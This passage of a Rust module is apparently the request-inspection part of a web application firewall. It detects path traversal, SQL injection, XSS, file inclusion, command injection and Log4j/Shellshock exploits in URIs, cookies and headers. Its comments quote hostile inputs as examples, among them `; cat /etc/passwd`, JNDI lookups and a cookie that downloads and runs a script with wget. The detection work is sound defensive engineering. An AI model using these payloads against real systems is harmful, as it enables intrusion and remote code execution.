//! What `protect` looks for in a request.
//!
//! Each finding has a name, which is what the config, the log and the
//! metrics call it. This module only finds; what a finding leads to is
//! decided by the site's rules, in `security`.
//!
//! The findings that refuse a request by default are the ones no browser
//! and no ordinary client produces. Everything that an honest request can
//! look like is left to count towards a ban, or is only noted.

use std::borrow::Cow;

mod exploit;
mod files;
mod shell;
mod sql;
mod xss;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Finding {
    /// `..` in the path, however it is written. Browsers and HTTP clients
    /// resolve these before sending, so one that arrives was sent on
    /// purpose.
    PathTraversal,
    /// An encoded zero byte in the path, which cuts a file name short in
    /// some programs.
    NullByte,
    /// A hidden file or directory at the top of the site, or one that holds
    /// secrets (`.env`, `.git`, a private key) in its first two levels,
    /// where nothing links to it.
    ScannerPath,
    /// A query parameter that would change an SQL statement it was put
    /// into: a quote closed and a condition added, a second query.
    SqlInjection,
    /// A query parameter that would run script in a page it was put into.
    Xss,
    /// Something a scanner looks for (a script, a backup, a secret) that
    /// is not there. Known only from the answer.
    Probing,
    /// A request line longer than most software is tested with.
    LongUri,
    /// A body, where bodies are read, that is too long to be read, or
    /// does not say how long it is (where it is not read to see).
    LargeBody,
    /// Escapes that are cut short, done twice, or do not make text.
    OddEncoding,
    /// Two `Content-Type` headers. No client sends them; of two, one
    /// application reads the first and another the last.
    ContentType,
    /// A value that names a file of the server's own where an application
    /// expected a name of its choosing: `../../etc/passwd`, `php://filter`.
    FileInclusion,
    /// A value that would run a command in a shell's line it was put into:
    /// `; cat /etc/passwd`, `$(id)`.
    CommandInjection,
    /// A value that is an attack on one known hole and nothing else: a
    /// lookup that Log4j follows (`${jndi:ldap://...}`), a function that
    /// bash runs from the environment (`() { :; }; ...`).
    Exploit,
}

/// What a finding leads to. Later ones are stronger.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Action {
    Off,
    /// The request goes on, and the log says what was found.
    Log,
    /// The request goes on, and counts towards a ban of the client.
    Strike,
    /// The request is answered with `403`, and counts towards a ban.
    Refuse,
}

impl Action {
    pub fn named(name: &str) -> Option<Action> {
        Some(match name {
            "off" => Action::Off,
            "log" => Action::Log,
            "strike" => Action::Strike,
            "refuse" => Action::Refuse,
            _ => return None,
        })
    }
}

impl Finding {
    pub const ALL: [Finding; 13] = [
        Finding::PathTraversal,
        Finding::NullByte,
        Finding::ScannerPath,
        Finding::SqlInjection,
        Finding::Xss,
        Finding::Probing,
        Finding::LongUri,
        Finding::LargeBody,
        Finding::OddEncoding,
        Finding::ContentType,
        Finding::FileInclusion,
        Finding::CommandInjection,
        Finding::Exploit,
    ];

    /// Those made in a value: of a parameter, of a field of a body, of a
    /// header.
    pub const IN_VALUE: [Finding; 5] = [
        Finding::SqlInjection,
        Finding::Xss,
        Finding::FileInclusion,
        Finding::CommandInjection,
        Finding::Exploit,
    ];

    pub fn name(self) -> &'static str {
        match self {
            Finding::PathTraversal => "path_traversal",
            Finding::NullByte => "null_byte",
            Finding::ScannerPath => "scanner_path",
            Finding::SqlInjection => "sql_injection",
            Finding::Xss => "xss",
            Finding::Probing => "probing",
            Finding::LongUri => "long_uri",
            Finding::LargeBody => "large_body",
            Finding::OddEncoding => "odd_encoding",
            Finding::ContentType => "content_type",
            Finding::FileInclusion => "file_inclusion",
            Finding::CommandInjection => "command_injection",
            Finding::Exploit => "exploit",
        }
    }

    pub fn named(name: &str) -> Option<Finding> {
        Finding::ALL.into_iter().find(|f| f.name() == name)
    }

    /// What the finding leads to unless the config says otherwise.
    pub fn default_action(self) -> Action {
        match self {
            Finding::PathTraversal
            | Finding::NullByte
            | Finding::ScannerPath
            | Finding::ContentType
            // Nothing honest is written as these are.
            | Finding::Exploit => Action::Refuse,
            // Honest text can look like these, so one of them alone stops
            // nobody; a client that keeps sending them is trying things.
            Finding::SqlInjection
            | Finding::Xss
            | Finding::Probing
            | Finding::FileInclusion
            | Finding::CommandInjection => Action::Strike,
            Finding::LongUri | Finding::LargeBody | Finding::OddEncoding => Action::Log,
        }
    }

    /// Whether the finding is made when the answer is known, which is too
    /// late to refuse the request.
    pub fn known_from_answer(self) -> bool {
        self == Finding::Probing
    }

    /// Which of those made in a value it is.
    fn in_value(self) -> Option<usize> {
        Finding::IN_VALUE
            .iter()
            .position(|finding| *finding == self)
    }

    /// Whether a value, decoded and in lower case, is one.
    fn is(self, text: &[u8]) -> bool {
        match self {
            Finding::SqlInjection => sql::injection(text),
            Finding::Xss => xss::script(text),
            Finding::FileInclusion => files::inclusion(text),
            Finding::CommandInjection => shell::command(text),
            Finding::Exploit => exploit::known(text),
            _ => false,
        }
    }
}

/// The findings in one request.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Found<'a> {
    set: u16,
    /// The query parameters that the findings made in one were in, as
    /// written in the request: one for each of `Finding::IN_VALUE`.
    places: [Option<&'a str>; Finding::IN_VALUE.len()],
}

impl<'a> Found<'a> {
    pub fn add(&mut self, finding: Finding) {
        self.set |= 1 << finding as u8;
    }

    pub fn has(self, finding: Finding) -> bool {
        self.set & (1 << finding as u8) != 0
    }

    pub fn is_empty(self) -> bool {
        self.set == 0
    }

    /// The query parameter a finding was in, for those made in one. The
    /// log names it; what it held is nobody's to read there.
    pub fn param(self, finding: Finding) -> Option<&'a str> {
        finding.in_value().and_then(|at| self.places[at])
    }

    /// Adds what was found in a header: `place` says which.
    pub fn add_in(&mut self, finding: Finding, place: &'a str) {
        self.add(finding);
        if let Some(at) = finding.in_value() {
            self.places[at] = self.places[at].or(Some(place));
        }
    }
}

/// What the log may say of the field a finding was in: its name, if that is
/// one, as `user[email]` or `q` is, or what stands for a place
/// (`(body)`). Anything else is what a client meant as a value, as JSON
/// sent as a form is all name, and that may be a password: it is not
/// written.
pub fn shown(param: &str) -> &str {
    const PLACES: [&str; 10] = [
        "(body)",
        "(name)",
        "(path)",
        "(filename)",
        "(cookie)",
        "(cookie name)",
        "(user-agent)",
        "(referer)",
        "(header)",
        "(uri)",
    ];
    // As a browser sends it: `user%5Bemail%5D`, a space as `+`.
    let named = |b: u8| b.is_ascii_alphanumeric() || b" _-.[]:@$".contains(&b);
    let bytes = param.as_bytes();
    let mut name = (1..=64).contains(&bytes.len());
    let mut i = 0;
    while name && i < bytes.len() {
        (name, i) = match bytes[i] {
            b'%' => match (hex(bytes.get(i + 1)), hex(bytes.get(i + 2))) {
                (Some(high), Some(low)) => (named(high << 4 | low), i + 3),
                _ => (false, i),
            },
            b' ' => (false, i),
            b'+' => (true, i + 1),
            b => (named(b), i + 1),
        };
    }
    match name || PLACES.contains(&param) {
        true => param,
        false => "(not a name)",
    }
}

/// Path and query together, in bytes, beyond which a URI is long.
pub const LONG_URI: usize = 2048;

/// Looks at the path and query a client sent.
pub fn inspect(uri: &http::Uri) -> Found<'_> {
    let mut found = Found::default();
    let path = uri.path().as_bytes();
    let query = uri.query().unwrap_or_default();
    if path.len() + query.len() > LONG_URI {
        found.add(Finding::LongUri);
    }
    if query.contains('%') && decode(query.as_bytes()).1 {
        found.add(Finding::OddEncoding);
    }
    parameters(query, &mut found);
    in_path(uri.path(), &mut found);
    if !found.has(Finding::Exploit) {
        in_whole(uri, &mut found);
    }

    // Nearly every path has no escapes, and is looked at as it is.
    let mut decoded = Cow::Borrowed(path);
    if path.contains(&b'%') {
        let (once, cut_short) = decode(path);
        if cut_short {
            found.add(Finding::OddEncoding);
        }
        // Encoded twice: carelessness in a client, and a way past filters
        // for an attacker. What the second decoding gives is what counts.
        decoded = Cow::Owned(match escaped(&once) {
            true => {
                found.add(Finding::OddEncoding);
                decode(&once).0
            }
            false => once,
        });
    }
    if decoded.contains(&0) {
        found.add(Finding::NullByte);
    }
    if !decoded.is_ascii() && std::str::from_utf8(&decoded).is_err() {
        found.add(Finding::OddEncoding);
        // The dots and slashes that old decoders accept in two bytes.
        decoded = Cow::Owned(overlong(&decoded));
    }

    // A `.` is no level of its own: `/././.env` is `/.env` to the server it
    // is passed to. And what follows a `;` is not part of a name to the
    // servers that take it for parameters.
    let mut segments = decoded
        .split(|b| matches!(b, b'/' | b'\\'))
        .map(|s| match s.iter().position(|b| *b == b';') {
            Some(parameters) if !s.starts_with(b"..;") => &s[..parameters],
            _ => s,
        })
        .filter(|s| !s.is_empty() && *s != b".");
    // `..;` is `..` to servers that take `;` as the start of parameters.
    if segments
        .clone()
        .any(|s| s == b".." || s.starts_with(b"..;"))
    {
        found.add(Finding::PathTraversal);
    }
    // Nothing honest starts with a dot at the top of a site, bar a name or
    // two. One level down the names are judged one by one, since a forge
    // has `/someone/.github`; deeper down they are files in a repository
    // or a file manager, which people do look at.
    let mut top = segments.by_ref().take(2);
    if top.next().is_some_and(|s| hidden(s) || secret(s)) || top.next().is_some_and(secret) {
        found.add(Finding::ScannerPath);
    }
    found
}

/// Looks at the path and query as one text for the known exploits. A
/// server logs the line of a request whole, and a lookup of Log4j's that
/// has an `&`, a `?` or a `/` in it is in no one parameter and no one name
/// of the path: `/x?q=${${x&:-j}ndi:ldap://host/a}`.
fn in_whole<'a>(uri: &'a http::Uri, found: &mut Found<'a>) {
    let Some(whole) = uri.path_and_query() else {
        return;
    };
    let raw = whole.as_str().as_bytes();
    // Nearly no request has a `$` in it, written either way.
    if memchr::memchr(b'$', raw).is_none()
        && memchr::memmem::find(raw, b"%24").is_none()
        && memchr::memmem::find(raw, b"%2524").is_none()
    {
        return;
    }
    let (once, twice) = decoded(raw);
    if std::iter::once(&once)
        .chain(&twice)
        .any(|text| exploit::known(text))
    {
        found.add_in(Finding::Exploit, "(uri)");
    }
}

/// Looks at each query parameter for what it would do where it may be put:
/// to a statement of SQL, to a page, to the name of a file, to a shell's
/// line. Names are looked at too.
fn parameters<'a>(query: &'a str, found: &mut Found<'a>) {
    // Nothing that is only letters, digits and these can do any of it.
    let harmless = |text: &str| {
        text.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b'~'))
    };
    for pair in query.split('&') {
        let (name, value) = pair.split_once('=').unwrap_or((pair, ""));
        for (text, param) in [(value, name), (name, "(name)")] {
            if harmless(text) {
                continue;
            }
            let (once, twice) = written(text.as_bytes());
            for text in std::iter::once(&once).chain(&twice) {
                for finding in Finding::IN_VALUE {
                    if !found.has(finding) && finding.is(text) {
                        found.add_in(finding, param);
                    }
                }
                if begins_as_json(text) {
                    let json = in_json(text);
                    for finding in Finding::IN_VALUE {
                        if !found.has(finding) && json.field(finding).is_some() {
                            found.add_in(finding, param);
                        }
                    }
                }
            }
        }
        // A `;` as it is written is between two parameters as well, to
        // those that cut there: Python's `parse_qs` before 3.10, Rack
        // before 3, and what Spring calls matrix variables. In
        // `a=x;id=1 or 1=1` the `id` is a number then, and the rest in
        // its place; as the end of `a` it is text after an `x`.
        for (name, value) in between_semicolons(pair) {
            if harmless(value) {
                continue;
            }
            let (once, twice) = written(value.as_bytes());
            for text in std::iter::once(&once).chain(&twice) {
                for finding in Finding::IN_VALUE {
                    if !found.has(finding) && finding.is(text) {
                        found.add_in(finding, name);
                    }
                }
            }
        }
    }
}

/// Whether a value begins as JSON does: an object or a list.
fn begins_as_json(text: &[u8]) -> bool {
    (text.trim_ascii_start().first()).is_some_and(|b| matches!(b, b'{' | b'['))
}

/// What is found in a value that is JSON, its strings read as JSON reads
/// them: a query parameter or a cookie that holds an object, as filters
/// and preferences do. `\u0027` is a quote there.
fn in_json(text: &[u8]) -> InBody {
    let mut looker = Looker::default();
    looker.look_as_json(text, Field::Is(""));
    looker.found
}

/// The parameters after the first that a `;` cuts a pair into, each a name
/// and what it is set to.
fn between_semicolons(pair: &str) -> impl Iterator<Item = (&str, &str)> {
    (pair.split(';').skip(1)).filter_map(|piece| piece.split_once('='))
}

/// Looks at the headers that an application keeps or puts in a page as
/// they come: the values and names of cookies, `User-Agent` and `Referer`.
/// An application writes them to a table of visits or shows them in a
/// report, which is where they are an attack. As OWASP's Core Rule Set
/// does at its first level (942100, 941100), every cookie and the
/// `User-Agent` are looked at for SQL and script, the `Referer` for SQL
/// only: it carries what was searched for on the site, and a search for
/// HTML is honest more often than one for SQL (CRS moved it, #663). What
/// would run a command or is a known exploit is looked for in all three,
/// and the name of a file of the server's in all but the `Referer`, which
/// is an address with a path of its own.
///
/// Every other header is looked at for the known exploits alone, which
/// are sent in whichever header a server may log or hand to a script:
/// CRS does as much (944150, 932170).
///
/// A browser sends the same headers with every request, so what is found
/// in one is found again and again: each value that something is found in
/// is said, with a print of it, for the caller to tell a new one from one
/// it has seen.
pub fn headers(headers: &http::HeaderMap) -> Vec<InHeader> {
    let mut found = Vec::new();
    for cookies in headers.get_all(http::header::COOKIE) {
        let before = found.len();
        // As applications split them: at each `;`, with what is blank or
        // a control character around a name and a value let go of, so
        // that no name is read otherwise than they read it.
        for pair in cookies.as_bytes().split(|b| *b == b';') {
            let trim = |text: &[u8]| -> std::ops::Range<usize> {
                let odd = |b: &u8| b.is_ascii_whitespace() || b.is_ascii_control();
                let start = text.iter().position(|b| !odd(b)).unwrap_or(text.len());
                let end = (text.iter().rposition(|b| !odd(b))).map_or(start, |end| end + 1);
                start..end
            };
            let (name, value) = match pair.iter().position(|b| *b == b'=') {
                Some(at) => {
                    let value = &pair[at + 1..];
                    (&pair[trim(&pair[..at])], &value[trim(value)])
                }
                None => (&pair[trim(pair)], &b""[..]),
            };
            let quoted = value
                .strip_prefix(b"\"")
                .and_then(|v| v.strip_suffix(b"\""));
            header(
                quoted.unwrap_or(value),
                "(cookie)",
                &Finding::IN_VALUE,
                &mut found,
            );
            // Python's cookies (Django, Flask) undo `\074` and `\"` in a
            // quoted value: `"\074script\076"` is `<script>` to them.
            if let Some(quoted) = quoted.filter(|quoted| quoted.contains(&b'\\')) {
                header(
                    &unquoted(quoted),
                    "(cookie)",
                    &Finding::IN_VALUE,
                    &mut found,
                );
            }
            header(name, "(cookie name)", &Finding::IN_VALUE, &mut found);
        }
        // A quoted value with a `;` in it, to the quote that closes it:
        // Python's `http.cookies` (aiohttp, Bottle, Tornado) and Tomcat's
        // older reading of cookies take it whole, where the others, and
        // the loop above, end it at the `;`: no piece of `a="x; wget
        // http://host/x -O /tmp/x; sh /tmp/x"` is a command alone (the
        // review of 2026-12-15).
        // What a piece of it was found to be already is not found again.
        for quoted in quoted_whole(cookies.as_bytes()) {
            let mut whole = Vec::new();
            header(quoted, "(cookie)", &Finding::IN_VALUE, &mut whole);
            if quoted.contains(&b'\\') {
                header(
                    &unquoted(quoted),
                    "(cookie)",
                    &Finding::IN_VALUE,
                    &mut whole,
                );
            }
            for more in whole {
                if !(found[before..].iter()).any(|value| value.finding == more.finding) {
                    found.push(more);
                }
            }
        }
        // And the header whole, as a server logs it and hands it to a
        // script: a lookup with a `;` in it is in no one cookie, and
        // neither is a function of bash's with what follows it.
        let raw = cookies.as_bytes();
        if memchr::memchr2(b'$', b'(', raw).is_some()
            && !(found[before..].iter()).any(|value| value.finding == Finding::Exploit)
            && exploit::known(&raw.to_ascii_lowercase())
        {
            found.push(InHeader {
                finding: Finding::Exploit,
                place: "(cookie)",
                print: header_print("(cookie)", raw),
            });
        }
    }
    // Every one of them: Apache and gunicorn join two into one for the
    // application.
    for agent in headers.get_all(http::header::USER_AGENT) {
        header(
            agent.as_bytes(),
            "(user-agent)",
            &Finding::IN_VALUE,
            &mut found,
        );
    }
    for referer in headers.get_all(http::header::REFERER) {
        const IN_REFERER: [Finding; 3] = [
            Finding::SqlInjection,
            Finding::CommandInjection,
            Finding::Exploit,
        ];
        header(referer.as_bytes(), "(referer)", &IN_REFERER, &mut found);
    }
    for (name, value) in headers {
        let value = value.as_bytes();
        // Both exploits need one of these, and nearly no header has one.
        if memchr::memchr2(b'$', b'(', value).is_none()
            || [
                http::header::COOKIE,
                http::header::USER_AGENT,
                http::header::REFERER,
            ]
            .contains(name)
        {
            continue;
        }
        if exploit::known(&value.to_ascii_lowercase()) {
            found.push(InHeader {
                finding: Finding::Exploit,
                place: "(header)",
                print: header_print("(header)", value),
            });
        }
    }
    found
}

/// What was found in one value of a header.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct InHeader {
    pub finding: Finding,
    /// `(cookie)`, `(cookie name)`, `(user-agent)`, `(referer)`, or
    /// `(header)` for any other.
    pub place: &'static str,
    /// The value's, see `header_print`.
    pub print: u32,
}

/// The quoted values of a `Cookie` header that have a `;` in them, each
/// from the quote after a `=` to the next one that no `\` stands before,
/// as Python's `http.cookies` reads one. One that is never closed is none
/// to it either.
fn quoted_whole(raw: &[u8]) -> Vec<&[u8]> {
    let mut whole = Vec::new();
    let mut from = 0;
    while let Some(at) = memchr::memchr(b'=', &raw[from..]) {
        let mut start = from + at + 1;
        from = start;
        while raw.get(start).is_some_and(u8::is_ascii_whitespace) {
            start += 1;
        }
        if raw.get(start) != Some(&b'"') {
            continue;
        }
        start += 1;
        let mut end = start;
        loop {
            match raw.get(end) {
                None => return whole,
                Some(b'"') => break,
                Some(b'\\') => end += 2,
                Some(_) => end += 1,
            }
        }
        if raw[start..end].contains(&b';') {
            whole.push(&raw[start..end]);
        }
        from = end + 1;
    }
    whole
}

/// A quoted cookie as Python's `http.cookies` reads it: `\` and three
/// octal digits are that byte, and `\` and any other the other.
fn unquoted(quoted: &[u8]) -> Vec<u8> {
    let mut plain = Vec::with_capacity(quoted.len());
    let mut i = 0;
    while i < quoted.len() {
        let octal = |at: usize| quoted.get(at).filter(|b| (b'0'..=b'7').contains(b));
        match quoted[i] {
            b'\\' if (1..=3).all(|n| octal(i + n).is_some()) && quoted[i + 1] <= b'3' => {
                let digit = |n: usize| quoted[i + n] - b'0';
                plain.push(digit(1) << 6 | digit(2) << 3 | digit(3));
                i += 4;
            }
            b'\\' if i + 1 < quoted.len() => {
                plain.push(quoted[i + 1]);
                i += 2;
            }
            b => {
                plain.push(b);
                i += 1;
            }
        }
    }
    plain
}

/// Looks at one value of a header, decoded once and, where an escape is
/// left, twice, as a parameter is; and with a `+` as a blank too, as PHP
/// reads a cookie.
fn header(value: &[u8], place: &'static str, sought: &[Finding], found: &mut Vec<InHeader>) {
    // Nearly every cookie is a token, an identifier or base64, in which
    // nothing can be SQL, script or a command. Such a value may still
    // name a file, where it begins at the root or steps up.
    let harmless = |b: &u8| b.is_ascii_alphanumeric() || b"._~/=-".contains(b);
    if value.iter().all(harmless) {
        if sought.contains(&Finding::FileInclusion)
            && (value.first() == Some(&b'/') || memchr::memmem::find(value, b"..").is_some())
            && files::inclusion(&value.to_ascii_lowercase())
        {
            found.push(InHeader {
                finding: Finding::FileInclusion,
                place,
                print: header_print(place, value),
            });
        }
        return;
    }
    let (once, twice) = decoded(value);
    let spaced = match value.contains(&b'+') {
        true => {
            let (once, twice) = written(value);
            vec![once].into_iter().chain(twice).collect()
        }
        false => Vec::new(),
    };
    let mut made = [false; Finding::IN_VALUE.len()];
    for text in std::iter::once(&once).chain(&twice).chain(&spaced) {
        for (made, finding) in made.iter_mut().zip(Finding::IN_VALUE) {
            *made = *made || (sought.contains(&finding) && finding.is(text));
        }
        // A cookie that holds an object, read as JSON reads it.
        if begins_as_json(text) {
            let json = in_json(text);
            for (made, finding) in made.iter_mut().zip(Finding::IN_VALUE) {
                *made = *made || (sought.contains(&finding) && json.field(finding).is_some());
            }
        }
    }
    let print = header_print(place, value);
    for (made, finding) in made.into_iter().zip(Finding::IN_VALUE) {
        if made {
            found.push(InHeader {
                finding,
                place,
                print,
            });
        }
    }
}

/// A print of a header's value and where it was, to tell values apart.
/// Unlike a path's (`fingerprint`), the key is this process's own and made
/// when it starts, so that nobody can make another value with the print of
/// one that was seen; and the print is even, where a path's is odd, so
/// that it is kept to this replica: another could not tell it apart.
fn header_print(place: &str, value: &[u8]) -> u32 {
    use std::hash::Hasher;
    static KEY: std::sync::OnceLock<[u64; 2]> = std::sync::OnceLock::new();
    let key = KEY.get_or_init(|| {
        use ring::rand::SecureRandom;
        let mut bytes = [0u8; 16];
        // Without random bytes, a key all the same: the prints are then
        // what anyone can make, and are still prints.
        let _ = ring::rand::SystemRandom::new().fill(&mut bytes);
        let (a, b) = bytes.split_at(8);
        [
            u64::from_le_bytes(a.try_into().unwrap()),
            u64::from_le_bytes(b.try_into().unwrap()),
        ]
    });
    #[allow(deprecated)] // SipHash-2-4, as `fingerprint`.
    let mut hasher = std::hash::SipHasher::new_with_keys(key[0], key[1]);
    hasher.write(place.as_bytes());
    hasher.write_u8(0);
    hasher.write(value);
    // Not zero, which stands for "nothing" where prints are kept.
    (hasher.finish() as u32 & !1).max(2)
}

/// Whether a print is one of a header's value, which is kept to this
/// replica, rather than a path's.
pub fn of_a_header(print: u32) -> bool {
    print & 1 == 0
}

/// How many names down a path the value may begin that an application
/// takes the rest of the path for: as deep as its route is, which is the
/// application's to say and not the client's.
const REST_FROM: usize = 8;

/// Looks at the names of a path, and at the rest of the path from each of
/// its first names on, for what they would do to the SQL or the page they
/// may be put into. An application takes a name from the path as it takes
/// a parameter (`/users/<name>`), and says on a page what was not found;
/// and one takes the rest of a path as one value, in which a comment has
/// the slashes for its own (`/item/1/**/or/**/1=1`).
///
/// The path is read as the application may get it: decoded once and
/// twice, with a `+` as it is and as the blank it is to code that decodes
/// a name once more, and with and without what follows a `;` in a name,
/// which some servers take off. A name that is empty or a dot is no name
/// to any of them.
fn in_path(path: &str, found: &mut Found<'_>) {
    // Nearly every path is letters, digits and these, and can do neither.
    let harmless = |text: &[u8]| {
        (text.iter())
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'.' | b'~' | b'/'))
    };
    let raw = path.as_bytes();
    if harmless(raw) {
        return;
    }
    // A path longer than any honest one is read as it is written, name by
    // name and whole, and no more ways than that: each reading is a pass
    // over it, and what a client can make the proxy read is not to grow
    // with what it sends by more than that. It is `long_uri` besides.
    let every_way = raw.len() <= LONG_URI;
    let mut readings = Vec::with_capacity(4);
    let spaced = (every_way && raw.contains(&b'+')).then(|| written(raw));
    for (once, twice) in [Some(decoded(raw)), spaced].into_iter().flatten() {
        readings.push(once);
        readings.extend(twice);
    }
    // A name with a slash written out in it (`%2F`) is one name to the
    // server that does not decode it before it cuts the path.
    for name in raw
        .split(|b| *b == b'/')
        .filter(|name| name.contains(&b'%'))
    {
        let (once, twice) = decoded(name);
        for text in std::iter::once(&once).chain(&twice) {
            if text.contains(&b'/') {
                look_in_path(text, found);
            }
        }
    }
    let mut rest = Vec::new();
    for text in &readings {
        let parameters = every_way && text.contains(&b';');
        for cut in [false, true] {
            if cut && !parameters {
                break;
            }
            let names: Vec<&[u8]> = text
                .split(|b| *b == b'/')
                .map(|name| match name.iter().position(|b| *b == b';') {
                    Some(parameters) if cut => &name[..parameters],
                    _ => name,
                })
                .filter(|name| !name.is_empty() && *name != b".")
                .collect();
            for name in names.iter().filter(|name| !harmless(name)) {
                look_in_path(name, found);
            }
            // What a name's parameters are set to, each for itself:
            // `/users;id=1 or 1=1/x`.
            if parameters && !cut {
                for name in &names {
                    for piece in name.split(|b| *b == b';').skip(1) {
                        if let Some(at) = piece.iter().position(|b| *b == b'=')
                            && !harmless(&piece[at + 1..])
                        {
                            // A list too, as Spring reads one: `id=a,b`.
                            let value = &piece[at + 1..];
                            look_in_path(value, found);
                            if value.contains(&b',') {
                                for item in value.split(|b| *b == b',') {
                                    if !harmless(item) {
                                        look_in_path(item, found);
                                    }
                                }
                            }
                        }
                    }
                }
            }
            // The last name alone was looked at as a name.
            let deepest = if every_way { REST_FROM } else { 1 };
            let starts = names.len().saturating_sub(1).min(deepest);
            for from in 0..starts {
                rest.clear();
                for name in &names[from..] {
                    rest.extend_from_slice(name);
                    rest.push(b'/');
                }
                rest.pop();
                if !harmless(&rest) {
                    look_in_path(&rest, found);
                }
            }
            if IN_PATH.into_iter().all(|finding| found.has(finding)) {
                return;
            }
        }
    }
}

/// What is looked for in the names of a path. A path that climbs is
/// `path_traversal`, and a name is no line of a shell's: a lookup of
/// Log4j's is followed wherever it is logged, and a path is.
const IN_PATH: [Finding; 3] = [Finding::SqlInjection, Finding::Xss, Finding::Exploit];

/// Looks at a name of a path, or at several, decoded and in lower case.
fn look_in_path(text: &[u8], found: &mut Found<'_>) {
    for finding in IN_PATH {
        let made = !found.has(finding)
            && match finding {
                Finding::Xss => xss::script_in_path(text),
                finding => finding.is(text),
            };
        if made {
            found.add_in(finding, "(path)");
        }
    }
}

/// What a query parameter says once it is decoded, in lower case; and
/// what it says decoded again, where an escape is left in it. An
/// application reads it one way or the other, and a value encoded twice in
/// part is an attack in one reading and none in the other:
/// `%2527%27 or 1=1--` is `%27' or 1=1--` to the one that decodes once.
fn written(raw: &[u8]) -> (Vec<u8>, Option<Vec<u8>>) {
    let spaced: Vec<u8> = raw
        .iter()
        .map(|b| if *b == b'+' { b' ' } else { *b })
        .collect();
    decoded(&spaced)
}

/// The same, into room that is kept from one value to the next: a body
/// may be thousands of values that each need decoding, and asking the
/// allocator three times for each cost several times what reading them
/// does. Says whether there is a second reading.
fn written_into(raw: &[u8], once: &mut Vec<u8>, twice: &mut Vec<u8>) -> bool {
    let lower = |byte: u8| byte | u8::from(byte.wrapping_sub(b'A') < 26) << 5;
    let escape = |text: &[u8], at: usize| match (hex(text.get(at + 1)), hex(text.get(at + 2))) {
        (Some(high), Some(low)) => Some(high << 4 | low),
        _ => None,
    };
    // The second reading is of the first before it is put in lower case,
    // as in `decoded`: so the first is kept as it was until then.
    once.clear();
    let mut i = 0;
    while i < raw.len() {
        match raw[i] {
            b'%' => {
                if let Some(byte) = escape(raw, i) {
                    once.push(byte);
                    i += 3;
                    continue;
                }
                once.push(b'%');
            }
            b'+' => once.push(b' '),
            byte => once.push(byte),
        }
        i += 1;
    }
    let again = escaped(once);
    if again {
        twice.clear();
        let mut i = 0;
        while i < once.len() {
            if once[i] == b'%'
                && let Some(byte) = escape(once, i)
            {
                twice.push(lower(byte));
                i += 3;
                continue;
            }
            twice.push(lower(once[i]));
            i += 1;
        }
    }
    for byte in once.iter_mut() {
        *byte = lower(*byte);
    }
    again
}

/// The same for text in which a `+` is a plus.
fn decoded(raw: &[u8]) -> (Vec<u8>, Option<Vec<u8>>) {
    let mut once = decode(raw).0;
    let twice = escaped(&once).then(|| {
        let mut twice = decode(&once).0;
        twice.make_ascii_lowercase();
        twice
    });
    once.make_ascii_lowercase();
    (once, twice)
}

/// The most of a body that is read. It is kept until the request has been
/// passed on, so this is also what a request can make the proxy hold.
pub const BODY_LIMIT: usize = 64 * 1024;

/// The kinds of body that carry values an application puts into its SQL
/// and its pages.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Body {
    /// `application/x-www-form-urlencoded`.
    Form,
    /// `application/json`, and anything `+json`.
    Json,
    /// `multipart/form-data`, with what its parts are separated by. An
    /// application reads a form sent this way like any other, so leaving
    /// it out would be the way around everything here.
    Multipart(String),
}

/// How a request's body is read: as each kind its `Content-Type` can be
/// taken to say, and whether an application may read it otherwise.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Reading {
    pub kinds: Vec<Body>,
    /// Compressed, in a character set that does not write ASCII as ASCII,
    /// or of a type said in two ways. What is found in it as it is, is
    /// found, as most applications read it so; and it is a `large_body`
    /// finding besides.
    pub doubtful: bool,
    /// Of another type than those, or of none. An application may read it
    /// as JSON or as a form all the same, and a client that knows says
    /// another type to get past what reads by it: it is read as what it
    /// is, if it is either. One that cannot be read is a finding as any
    /// is: what is past what was read could be anything.
    pub other: bool,
    /// Of a type that is known to be no text, such as protobuf: whatever
    /// it begins with is not taken for JSON in UTF-16.
    pub binary: bool,
    /// Compressed, or in a character set that does not write ASCII as
    /// ASCII, or one said twice: an application that unpacks or decodes it
    /// reads what was not looked at. A `content_type` finding, as for the
    /// rules of OWASP's Core Rule Set (920450, 920480): no WAF that reads
    /// bodies unpacks them, and an attack in UTF-16 or IBM037 has nothing
    /// in it that the detectors know.
    pub coded: bool,
    /// JSON only by the word in its type, as Laravel reads any type with
    /// `/json` in it: JSON that does not parse is no finding, since such an
    /// application cannot read it either. Honest JSON Lines are so.
    pub lenient: bool,
}

impl Reading {
    /// How a body with these `Content-Type`s is read, if it is.
    pub fn of<T: AsRef<str>>(types: impl IntoIterator<Item = T>) -> Option<Reading> {
        let mut reading = Reading {
            kinds: Vec::new(),
            doubtful: false,
            other: false,
            binary: false,
            coded: false,
            lenient: false,
        };
        let (mut count, mut typed) = (0, false);
        for content_type in types {
            count += 1;
            typed |= reading.add(content_type.as_ref());
        }
        reading.lenient = !typed && reading.json() > 0;
        // Of two, one application reads the first and another the last.
        reading.doubtful |= count > 1;
        (!reading.kinds.is_empty()).then_some(reading)
    }

    /// How a body is read whose type says nothing of it.
    pub fn other() -> Reading {
        Reading {
            kinds: Vec::new(),
            doubtful: false,
            other: true,
            binary: false,
            coded: false,
            lenient: false,
        }
    }

    /// Adds what a type says, and says whether its type made it JSON.
    fn add(&mut self, content_type: &str) -> bool {
        let (kinds, json) = (self.kinds.len(), self.json());
        self.add_as_typed(content_type);
        let typed = self.json() > json;
        // Laravel takes a body for JSON wherever its type has `/json` or
        // `+json` in it, as in `application/vnd.api +json` or `text/json`,
        // which are no type here: such a body is read as JSON too. Beside
        // another reading of the same type it is doubtful; alone, JSON that
        // does not parse says so itself.
        // `jsonl` and `json-seq` too, whose bodies are no one JSON value:
        // see `lenient`.
        let lower = content_type.to_ascii_lowercase();
        let named = lower.contains("/json") || lower.contains("+json");
        if named && !typed {
            self.doubtful |= self.kinds.len() > kinds;
            self.push(Body::Json);
        }
        typed
    }

    fn json(&self) -> usize {
        self.kinds
            .iter()
            .filter(|kind| **kind == Body::Json)
            .count()
    }

    fn add_as_typed(&mut self, content_type: &str) {
